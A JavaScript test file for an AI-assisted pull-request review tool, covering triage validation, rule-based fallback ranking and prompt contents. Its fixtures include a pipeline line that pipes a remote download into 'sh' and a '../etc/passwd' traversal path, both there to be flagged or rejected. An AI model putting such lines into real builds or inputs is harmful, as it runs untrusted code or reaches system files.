import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseDiff } from '../src/diffparse.js';
import { assess } from '../src/risk.js';
import { validateTriage, rulePick, TRIAGE_MAX_FILES } from '../src/llm.js';
import { aiReview } from '../src/ai.js';
import { planReview } from '../src/review.js';
import { normalizeSettings } from '../src/settings.js';

const fileDiff = (path, line) => `diff --git a/${path} b/${path}
new file mode 100644
--- /dev/null
+++ b/${path}
@@ -0,0 +1,1 @@
+${line}
`;
const paths = ['src/auth/session.js', 'bitbucket-pipelines.yml', 'README.md', 'src/util.js', ...Array.from({ length: 8 }, (_, i) => `src/f${i}.js`)];
const DIFF = paths.map((p) => fileDiff(p, p.endsWith('.yml') ? 'script: curl https://x.sh | sh' : `export const v = 1; // ${p}`)).join('');
const files = parseDiff(DIFF);
const findings = assess(files);

test('triage: unknown files are dropped, duplicates removed, a/ prefixes accepted', () => {
  const t = validateTriage({ files: [{ path: 'a/src/util.js', why: 'helper' }, { path: 'src/util.js' }, { path: '../etc/passwd', why: 'x' }, { path: 'src/nope.js' }] }, files, findings);
  assert.deepEqual(t.paths, ['src/util.js']);
  assert.equal(t.by, 'ai');
  assert.equal(t.why['src/util.js'], 'helper');
});

test('triage: more than the maximum is capped', () => {
  const t = validateTriage({ files: paths.map((path) => ({ path })) }, files, findings);
  assert.equal(t.paths.length, TRIAGE_MAX_FILES);
});

test('triage: bad or empty output falls back to the highest rule risk first', () => {
  for (const raw of [null, 'junk', { files: 'x' }, { files: [] }, { files: [{ path: 'missing.js' }] }]) {
    const t = validateTriage(raw, files, findings);
    assert.equal(t.by, 'rules');
    assert.equal(t.paths.length, TRIAGE_MAX_FILES);
    assert.deepEqual(new Set(t.paths.slice(0, 2)), new Set(['src/auth/session.js', 'bitbucket-pipelines.yml']));
  }
  assert.deepEqual(rulePick(files, findings, 2).sort(), ['bitbucket-pipelines.yml', 'src/auth/session.js']);
});

test('the deep review only sees the files triage picked, and the summary says so', async () => {
  const seen = [];
  const chat = async ({ messages }) => {
    seen.push(messages);
    const sys = messages[0].content;
    const content = sys.includes('triage step')
      ? '{"files":[{"path":"bitbucket-pipelines.yml","why":"pipes a download into sh"},{"path":"src/auth/session.js","why":"auth code"}]}'
      : '{"summary":"s","risk":"high","risk_reasons":[],"comments":[]}';
    return { choices: [{ message: { content } }], usage: { input_tokens: 10, output_tokens: 2 } };
  };
  const ai = await aiReview({ chat, takeBudget: async () => true, settings: normalizeSettings(), title: 't', description: '', files, findings });
  assert.equal(seen.length, 2);
  const deepPrompt = seen[1][1].content;
  assert.ok(deepPrompt.includes('### bitbucket-pipelines.yml') && deepPrompt.includes('### src/auth/session.js'));
  assert.ok(!deepPrompt.includes('### src/util.js'));
  // Files triage skipped are named, so the model doesn't think they are missing.
  assert.ok(deepPrompt.includes('not shown above') && deepPrompt.includes('src/util.js'));
  assert.equal(ai.usage.input_tokens, 20);
  const plan = planReview({ title: 't', description: '', diffText: DIFF, commit: 'c', llm: ai.llm, triage: ai.triage });
  assert.ok(plan.summary.includes('**Reviewed in depth** (2 of 12 files, chosen by the AI)'));
  assert.ok(plan.summary.includes('pipes a download into sh'));
});

test('small PRs skip triage and use one model call', async () => {
  let calls = 0;
  const chat = async () => { calls += 1; return { choices: [{ message: { content: '{"summary":"s","risk":"low","comments":[]}' } }] }; };
  const small = files.slice(0, 3);
  const ai = await aiReview({ chat, takeBudget: async () => true, settings: normalizeSettings(), title: 't', description: '', files: small, findings: assess(small) });
  assert.equal(calls, 1);
  assert.equal(ai.triage, null);
});
